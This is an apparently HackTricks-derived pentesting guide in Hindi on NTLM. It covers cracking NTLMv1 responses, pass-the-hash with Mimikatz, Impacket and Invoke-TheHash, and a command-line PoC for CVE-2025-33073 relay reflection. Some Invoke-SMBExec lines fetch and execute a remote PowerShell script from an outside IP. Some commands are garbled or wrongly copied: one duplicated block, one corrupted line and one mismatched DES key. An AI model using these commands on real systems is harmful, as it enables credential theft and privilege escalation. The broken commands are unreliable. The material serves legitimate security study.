# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

जिन परिवेशों में **Windows XP और Server 2003** का उपयोग किया जा रहा है, वहाँ LM (Lan Manager) हैश इस्तेमाल किए जाते हैं, हालाँकि यह व्यापक रूप से ज्ञात है कि इनसे आसानी से छेड़छाड़ की जा सकती है। एक विशिष्ट LM हैश, `AAD3B435B51404EEAAD3B435B51404EE`, दर्शाता है कि LM का उपयोग नहीं किया जा रहा है; यह एक खाली स्ट्रिंग का हैश है।

डिफ़ॉल्ट रूप से, **Kerberos** प्रमाणीकरण प्रोटोकॉल प्राथमिक रूप से उपयोग किया जाता है। NTLM (NT LAN Manager) कुछ विशिष्ट परिस्थितियों में काम आता है: Active Directory की अनुपस्थिति, डोमेन का मौजूद न होना, अनुचित कॉन्फ़िगरेशन के कारण Kerberos का काम न करना, या वैध होस्टनाम के बजाय IP पते का उपयोग करके कनेक्शन का प्रयास करना।

नेटवर्क पैकेट में **"NTLMSSP"** हेडर की मौजूदगी NTLM प्रमाणीकरण प्रक्रिया का संकेत देती है।

प्रमाणीकरण प्रोटोकॉल—LM, NTLMv1 और NTLMv2—के लिए समर्थन `%windir%\Windows\System32\msv1\_0.dll` पर स्थित एक विशिष्ट DLL द्वारा प्रदान किया जाता है।

**मुख्य बातें**:

- LM हैश असुरक्षित होते हैं और एक खाली LM हैश (`AAD3B435B51404EEAAD3B435B51404EE`) इसके उपयोग न होने का संकेत देता है।
- Kerberos डिफ़ॉल्ट प्रमाणीकरण विधि है; NTLM का उपयोग केवल कुछ विशेष परिस्थितियों में किया जाता है।
- NTLM प्रमाणीकरण पैकेटों की पहचान "NTLMSSP" हेडर से की जा सकती है।
- LM, NTLMv1 और NTLMv2 प्रोटोकॉल को सिस्टम फ़ाइल `msv1\_0.dll` द्वारा समर्थन दिया जाता है।

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 और NTLMv2

आप जाँच सकते हैं और कॉन्फ़िगर कर सकते हैं कि कौन-सा प्रोटोकॉल इस्तेमाल किया जाएगा:

### GUI

_secpol.msc_ चलाएँ -> Local policies -> Security Options -> Network Security: LAN Manager authentication level। इसके 6 स्तर हैं (0 से 5 तक)।

![LM, NTLMv1 और NTLMv2 - GUI: secpol.msc चलाएँ - Local policies - Security Options - Network Security: LAN Manager authentication level। इसके 6 स्तर हैं (0 से 5 तक)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>रजिस्ट्री

इससे स्तर 5 सेट होगा:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

संभावित मान:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>बुनियादी NTLM डोमेन प्रमाणीकरण योजना

1. **उपयोगकर्ता** अपने **क्रेडेंशियल** दर्ज करता है
2. क्लाइंट मशीन **प्रमाणीकरण अनुरोध भेजती है** , जिसमें **डोमेन का नाम** और **उपयोगकर्ता नाम** शामिल होते हैं
3. **सर्वर** **चुनौती** भेजता है
4. **क्लाइंट एन्क्रिप्ट करता है** **चैलेंज** को पासवर्ड के हैश को कुंजी के रूप में इस्तेमाल करके और उसे प्रतिक्रिया के रूप में भेजता है
5. **सर्वर** **डोमेन नियंत्रक** को **डोमेन का नाम, उपयोगकर्ता नाम, चुनौती और प्रतिक्रिया** भेजता है। यदि Active Directory **कॉन्फ़िगर नहीं है** या डोमेन का नाम सर्वर का नाम है, तो क्रेडेंशियल की **स्थानीय रूप से जाँच** की जाती है।
6. **डोमेन नियंत्रक जाँचता है कि सब कुछ सही है या नहीं** और जानकारी सर्वर को भेजता है

**सर्वर** और **डोमेन नियंत्रक** **Netlogon** सर्वर के ज़रिए **सुरक्षित चैनल** बना सकते हैं, क्योंकि डोमेन नियंत्रक को सर्वर का पासवर्ड पता होता है (यह **NTDS.DIT** डेटाबेस में होता है)।

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>स्थानीय NTLM प्रमाणीकरण योजना

प्रमाणीकरण **पहले बताए गए तरीके जैसा ही है, लेकिन** **सर्वर** को **SAM** फ़ाइल में प्रमाणीकरण का प्रयास करने वाले **उपयोगकर्ता का हैश** पता होता है। इसलिए, डोमेन नियंत्रक से पूछने के बजाय, **सर्वर खुद जाँचता है** कि उपयोगकर्ता प्रमाणीकरण कर सकता है या नहीं।

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>NTLMv1 चुनौती

**चुनौती की लंबाई 8 बाइट** है और **प्रतिक्रिया की लंबाई 24 बाइट** है।

**NT हैश (16 बाइट)** को **तीन हिस्सों में बाँटा जाता है, हर हिस्सा 7 बाइट का** (7B + 7B + (2B+0x00\*5)): **आख़िरी हिस्से में शून्य भरे जाते हैं**। फिर, **चुनौती** को प्रत्येक हिस्से के साथ **अलग-अलग कूटबद्ध** किया जाता है और **प्राप्त** कूटबद्ध बाइट्स को **जोड़** दिया जाता है। कुल: 8B + 8B + 8B = 24 बाइट्स।

**समस्याएँ**:

- **यादृच्छिकता** का अभाव
- NT हैश खोजने के लिए तीनों हिस्सों पर **अलग-अलग हमला किया जा सकता है**
- **DES को तोड़ा जा सकता है**
- तीसरी कुंजी में हमेशा **5 शून्य** होते हैं।
- **एक ही चुनौती** दिए जाने पर **प्रतिक्रिया** भी **एक जैसी** होगी। इसलिए, आप पीड़ित को **चुनौती** के रूप में "**1122334455667788**" स्ट्रिंग दे सकते हैं और **पहले से गणना की गई रेनबो टेबलों** का उपयोग करके इस्तेमाल की गई प्रतिक्रिया पर हमला कर सकते हैं।

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1 हमला

आधुनिक परिवेशों में अनियंत्रित डेलिगेशन कम आम है, लेकिन पहुँच योग्य **Print Spooler सेवा** का दुरुपयोग करके अब भी ऐसे होस्ट से प्रमाणीकरण करवाया जा सकता है।

आप AD पर पहले से मौजूद कुछ क्रेडेंशियल/सत्रों का दुरुपयोग करके **अपने नियंत्रण वाले होस्ट** के विरुद्ध **प्रिंटर से प्रमाणीकरण करने के लिए कह** सकते हैं। फिर, `metasploit auxiliary/server/capture/smb` या `responder` का इस्तेमाल करके आप **प्रमाणीकरण चुनौती को 1122334455667788 पर सेट** कर सकते हैं, प्रमाणीकरण प्रयास को कैप्चर कर सकते हैं, और यदि यह **NTLMv1** का उपयोग करके किया गया था, तो आप इसे **क्रैक** कर पाएँगे।\
यदि आप `responder` का उपयोग कर रहे हैं, तो आप **फ़्लैग `--lm` का उपयोग** करके **डाउनग्रेड** करने की कोशिश कर सकते हैं **प्रमाणीकरण** को।\
_ध्यान दें कि इस तकनीक के लिए प्रमाणीकरण NTLMv1 का उपयोग करके किया जाना चाहिए (NTLMv2 मान्य नहीं है)।_

याद रखें कि प्रिंटर प्रमाणीकरण के दौरान कंप्यूटर खाते का उपयोग करेगा, और कंप्यूटर खातों में **लंबे और बेतरतीब पासवर्ड** होते हैं, जिन्हें आम **डिक्शनरी** का उपयोग करके **शायद आप क्रैक नहीं कर पाएँगे**। लेकिन **NTLMv1** प्रमाणीकरण में **DES का उपयोग होता है** ([यहाँ अधिक जानकारी](#ntlmv1-challenge)), इसलिए DES क्रैक करने के लिए विशेष रूप से बनाई गई कुछ सेवाओं का उपयोग करके आप इसे क्रैक कर पाएँगे (उदाहरण के लिए, आप [https://crack.sh/](https://crack.sh) या [https://ntlmv1.com/](https://ntlmv1.com) का उपयोग कर सकते हैं)।

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Hashcat से NTLMv1 पर हमला

NTLMv1 पर [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi) से भी हमला किया जा सकता है, जो कैप्चर किए गए NTLMv1 संदेशों को Hashcat के लिए उपयुक्त फ़ॉर्मैट में बदलता है।<sup>[[1]](#references)</sup>

कमांड

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

नीचे दिया गया आउटपुट देगा:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

इस सामग्री वाली फ़ाइल बनाएँ:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Hashcat चलाएँ (इसे वितरित रूप से चलाने के लिए hashtopolis जैसे टूल का उपयोग करना बेहतर है), क्योंकि अन्यथा इसमें कई दिन लगेंगे।

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

इस मामले में हमें पता है कि इसका पासवर्ड password है, इसलिए डेमो के लिए हम शॉर्टकट अपनाएँगे:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

अब हमें क्रैक की गई DES कुंजियों को NTLM हैश के भागों में बदलने के लिए hashcat-utilities का उपयोग करना होगा:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

आख़िर में, अंतिम भाग:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

इन्हें एक साथ जोड़ें:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>NTLMv2 चैलेंज

**चैलेंज की लंबाई 8 बाइट है** और **2 प्रतिक्रियाएँ भेजी जाती हैं**: एक **24 बाइट** लंबी होती है और **दूसरी** की लंबाई **परिवर्तनीय** होती है।

**पहली प्रतिक्रिया** **क्लाइंट और डोमेन** से बनी **स्ट्रिंग** को **HMAC_MD5** से एन्क्रिप्ट करके बनाई जाती है, और **NT हैश** के **MD4 हैश** को **कुंजी** के रूप में उपयोग करके। इसके बाद, **परिणाम** को **कुंजी** के रूप में लेकर **चैलेंज** को **HMAC_MD5** से एन्क्रिप्ट किया जाता है। इसमें **8 बाइट का क्लाइंट चैलेंज जोड़ा जाएगा**। कुल: 24 B.

**दूसरी प्रतिक्रिया** **कई मानों** का उपयोग करके बनाई जाती है (एक नया क्लाइंट चैलेंज, **टाइमस्टैम्प** जो **रीप्ले हमलों** को रोकता है...)।

यदि आपके पास **सफल प्रमाणीकरण विनिमय वाला PCAP** है, तो डोमेन, उपयोगकर्ता नाम, सर्वर चैलेंज और NTLMv2 प्रतिक्रिया निकालें, कैप्चर को Hashcat के लिए फ़ॉर्मैट करें और पासवर्ड रिकवरी का प्रयास करने के लिए मोड `5600` का उपयोग करें। संग्रहीत व्यावहारिक वॉकथ्रू में पैकेट-फ़ील्ड निकालने की प्रक्रिया दी गई है, जबकि Hashcat के उदाहरण मौजूदा स्वीकृत फ़ॉर्मैट बताते हैं।<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>पास-द-हैश

**एक बार आपके पास पीड़ित का हैश आ जाए**, तो आप इसका इस्तेमाल **उसका रूप धारण** करने के लिए कर सकते हैं।\
आपको ऐसे **टूल** का इस्तेमाल करना होगा जो उस **हैश** का उपयोग करके **NTLM प्रमाणीकरण** **करे** , **या** आप एक नया **sessionlogon** बना सकते हैं और उस **हैश** को **LSASS** के अंदर **इंजेक्ट** कर सकते हैं, ताकि जब भी **NTLM प्रमाणीकरण किया जाए**, उस **हैश का इस्तेमाल हो।** mimikatz यही करता है।

**कृपया याद रखें कि आप कंप्यूटर खातों का उपयोग करके भी पास-द-हैश हमले कर सकते हैं।**

### **Mimikatz**

**इसे एडमिनिस्ट्रेटर के रूप में चलाना आवश्यक है**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

यह मौजूदा स्थानीय उपयोगकर्ता के अंतर्गत एक प्रोसेस शुरू करता है, जबकि LSASS दिए गए क्रेडेंशियल को उसके आउटबाउंड नेटवर्क लॉगऑन से जोड़ता है। इसके बाद आप दिए गए उपयोगकर्ता के रूप में नेटवर्क संसाधनों तक पहुँच सकते हैं—`runas /netonly` की तरह—बिना प्लेनटेक्स्ट पासवर्ड जाने।

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Linux से पास-द-हैश

आप Linux से पास-द-हैश का उपयोग करके Windows मशीनों पर कोड निष्पादन प्राप्त कर सकते हैं।\
[**Impacket PsExec के साथ पास-द-हैश निष्पादन के व्यावहारिक उदाहरण देखें।**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Impacket के Windows कंपाइल किए गए टूल

आप [Windows के लिए impacket बाइनरी यहाँ से डाउनलोड](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries) कर सकते हैं।

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (इस मामले में आपको एक कमांड निर्दिष्ट करनी होगी; इंटरैक्टिव शेल प्राप्त करने के लिए cmd.exe और powershell.exe मान्य नहीं हैं)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Impacket की कई अन्य बाइनरी भी हैं...

### Invoke-TheHash

आप PowerShell स्क्रिप्ट यहाँ से प्राप्त कर सकते हैं: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

यह फ़ंक्शन पिछले मोड को एक साथ जोड़ता है। आप **कई होस्ट** दे सकते हैं, चुने हुए लक्ष्यों को बाहर रख सकते हैं, और _SMBExec, WMIExec, SMBClient,_ या _SMBEnum_ चुन सकते हैं। यदि आप **SMBExec** या **WMIExec** को _**Command**_ पैरामीटर के बिना चुनते हैं, तो यह केवल जाँचता है कि आपके पास पर्याप्त अनुमतियाँ हैं या नहीं।

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM के ज़रिए हैश पास करना](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows क्रेडेंशियल संपादक (WCE)

**इसे प्रशासक के रूप में चलाना आवश्यक है**

यह टूल mimikatz जैसा ही काम करेगा (LSASS मेमोरी में बदलाव)।

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>उपयोगकर्ता नाम और पासवर्ड के साथ मैन्युअल Windows रिमोट निष्पादन


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Windows होस्ट से क्रेडेंशियल निकालना

अधिक जानकारी के लिए, [**Windows क्रेडेंशियल चुराना**](../stealing-credentials/README.md) देखें।

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Internal Monologue हमला

Internal Monologue हमला एक गुप्त क्रेडेंशियल-निष्कर्षण तकनीक है, जो हमलावर को पीड़ित की मशीन से NTLM हैश प्राप्त करने देती है, **बिना LSASS प्रक्रिया के साथ सीधे संपर्क किए**। Mimikatz के विपरीत, जो सीधे मेमोरी से हैश पढ़ता है और जिसे एंडपॉइंट सुरक्षा समाधान या Credential Guard अक्सर रोक देते हैं, यह हमला **Security Support Provider Interface (SSPI) के ज़रिए NTLM प्रमाणीकरण पैकेज (MSV1_0) को स्थानीय कॉल करने** का उपयोग करता है। हमलावर पहले **NTLM सेटिंग्स को डाउनग्रेड करता है** (जैसे, LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic), ताकि NetNTLMv1 की अनुमति सुनिश्चित हो। फिर वे चल रही प्रक्रियाओं से प्राप्त मौजूदा उपयोगकर्ता टोकन का प्रतिरूपण करते हैं और ज्ञात चैलेंज का उपयोग करके NetNTLMv1 प्रतिक्रियाएँ बनाने के लिए स्थानीय रूप से NTLM प्रमाणीकरण शुरू करते हैं।<sup>[[4]](#references)</sup>

इन NetNTLMv1 प्रतिक्रियाओं को हासिल करने के बाद, हमलावर **पहले से गणना की गई रेनबो टेबल्स** का उपयोग करके मूल NTLM हैश शीघ्रता से पुनः प्राप्त कर सकता है, जिससे पार्श्व गति के लिए आगे Pass-the-Hash हमले संभव होते हैं। महत्वपूर्ण रूप से, Internal Monologue हमला गुप्त बना रहता है, क्योंकि यह नेटवर्क ट्रैफ़िक उत्पन्न नहीं करता, कोड इंजेक्ट नहीं करता और सीधे मेमोरी डंप भी शुरू नहीं करता। इसलिए पारंपरिक Mimikatz जैसे तरीकों की तुलना में रक्षकों के लिए इसका पता लगाना कठिन होता है।

यदि लागू सुरक्षा नीतियों के कारण NetNTLMv1 स्वीकार नहीं किया जाता है, तो हमलावर NetNTLMv1 प्रतिक्रिया प्राप्त करने में विफल हो सकता है।

इस स्थिति से निपटने के लिए, Internal Monologue टूल को अपडेट किया गया: NetNTLMv1 विफल होने पर भी यह `AcceptSecurityContext()` का उपयोग करके गतिशील रूप से सर्वर टोकन प्राप्त करता है, ताकि **NetNTLMv2 प्रतिक्रियाएँ हासिल की जा सकें**। हालांकि NetNTLMv2 को क्रैक करना कहीं अधिक कठिन है, फिर भी यह सीमित परिस्थितियों में रिले हमलों या ऑफ़लाइन ब्रूट-फ़ोर्स के लिए रास्ता खोलता है।

PoC यहाँ पाया जा सकता है: **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM Relay और Responder

**इन हमलों को करने के बारे में अधिक विस्तृत मार्गदर्शिका यहाँ पढ़ें:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>नेटवर्क कैप्चर से NTLM चैलेंज पार्स करना

**आप इसका उपयोग कर सकते हैं** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>सीरियलाइज़्ड SPN के ज़रिए NTLM और Kerberos *रिफ्लेक्शन* (CVE-2025-33073)

Windows में कई ऐसी सुरक्षा व्यवस्थाएँ हैं, जो *रिफ्लेक्शन* हमलों को रोकने का प्रयास करती हैं। इन हमलों में किसी होस्ट से शुरू हुआ NTLM (या Kerberos) प्रमाणीकरण SYSTEM विशेषाधिकार पाने के लिए उसी **होस्ट** पर वापस रिले किया जाता है।  

Microsoft ने MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) और बाद के पैच के साथ अधिकांश सार्वजनिक चेन तोड़ दीं, हालाँकि **CVE-2025-33073** दिखाता है कि **SMB क्लाइंट द्वारा Service Principal Names (SPNs) को काटने** के तरीके का दुरुपयोग करके सुरक्षा उपायों को अब भी बायपास किया जा सकता है, जब उनमें *marshalled* (सीरियलाइज़ की गई) target-info हो।<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>बग का संक्षिप्त सार
1. हमलावर एक **DNS A-record** पंजीकृत करता है, जिसका लेबल एक marshalled SPN को एन्कोड करता है – उदाहरण के लिए
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. पीड़ित को उस होस्टनाम पर प्रमाणीकरण करने के लिए मजबूर किया जाता है (PetitPotam, DFSCoerce आदि)।
3. जब SMB क्लाइंट target string `cifs/srv11UWhRCAAAAA…` को `lsasrv!LsapCheckMarshalledTargetInfo` में पास करता है, तो `CredUnmarshalTargetInfo` का कॉल सीरियलाइज़ किए गए blob को **हटा देता** है, जिससे **`cifs/srv1`** बचता है।
4. `msv1_0!SspIsTargetLocalhost` (या Kerberos का समकक्ष) अब target को *localhost* मानता है, क्योंकि होस्ट का छोटा हिस्सा कंप्यूटर के नाम (`SRV1`) से मेल खाता है।
5. नतीजतन, सर्वर `NTLMSSP_NEGOTIATE_LOCAL_CALL` सेट करता है और **LSASS का SYSTEM access-token** संदर्भ में जोड़ देता है (Kerberos के लिए SYSTEM-चिह्नित subsession key बनाई जाती है)।
6. उस प्रमाणीकरण को `ntlmrelayx.py` **या** `krbrelayx.py` के साथ रिले करने से उसी होस्ट पर पूरे SYSTEM अधिकार मिल जाते हैं।<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>त्वरित PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>पैच और शमन उपाय
* **CVE-2025-33073** के लिए KB पैच `mrxsmb.sys::SmbCeCreateSrvCall` में एक जाँच जोड़ता है, जो marshalled जानकारी वाले target के किसी भी SMB कनेक्शन को ब्लॉक करती है (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`)।<sup>[[5]](#references)[[6]](#references)</sup>
* SMB रिले destinations पर **SMB signing** लागू करें। अन्य destinations के लिए, उस प्रोटोकॉल की अपनी signing या Extended Protection आवश्यकताओं और पैच स्तर का आकलन करें; केवल SMB signing से यह तय नहीं होता कि HTTPS WinRM रिले संभव है या नहीं।
* `*<base64>...*`जैसे DNS रिकॉर्ड की निगरानी करें और coercion vectors (PetitPotam, DFSCoerce, AuthIP...) को ब्लॉक करें।

### <span class="translation-source-anchor" id="detection-ideas"></span>पता लगाने के तरीके
* ऐसे `NTLMSSP_NEGOTIATE_LOCAL_CALL` वाले नेटवर्क कैप्चर, जिनमें क्लाइंट IP ≠ सर्वर IP हो।
* ऐसा Kerberos AP-REQ जिसमें subsession key हो और क्लाइंट principal होस्टनाम के बराबर हो।
* Windows Event 4624/4648 में SYSTEM लॉगऑन के तुरंत बाद उसी होस्ट से दूरस्थ SMB writes।<sup>[[5]](#references)</sup>

सीरियलाइज़ किया गया target-information DNS नाम, मजबूर किए गए प्रमाणीकरण को हमलावर की ओर मोड़कर AD CS web-enrollment endpoint पर **क्रॉस-प्रोटोकॉल रिले** भी करा सकता है। यह same-host reflection से अलग परिणाम है: [ESC8 enrollment की शर्तों](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), DNS-write अधिकार, एक coercion path और target के पैच स्तर का स्वतंत्र रूप से आकलन किया जाना चाहिए।

**मार्च 2026** के उस स्थानीय रिफ्लेक्शन संस्करण के लिए, जो **SMB के मनमाने पोर्ट** और **TCP कनेक्शन के पुनः उपयोग** का दुरुपयोग करके `NT AUTHORITY\SYSTEM` तक पहुँचता है, देखें:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ
- [1] [evilmog/ntlmv1-multi – NTLMv1 मल्टीटूल](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcat के उदाहरण हैश – NetNTLMv2 (mode 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell से पास-द-हैश उपयोगिताएँ](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [आंतरिक एकालाप हमला: LSASS को छुए बिना NTLM हैश प्राप्त करना](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM रिफ्लेक्शन अब मृत है, NTLM रिफ्लेक्शन अमर रहे!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [NTLMv2 हैश क्रैक करना – 801Labs (इंटरनेट आर्काइव)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
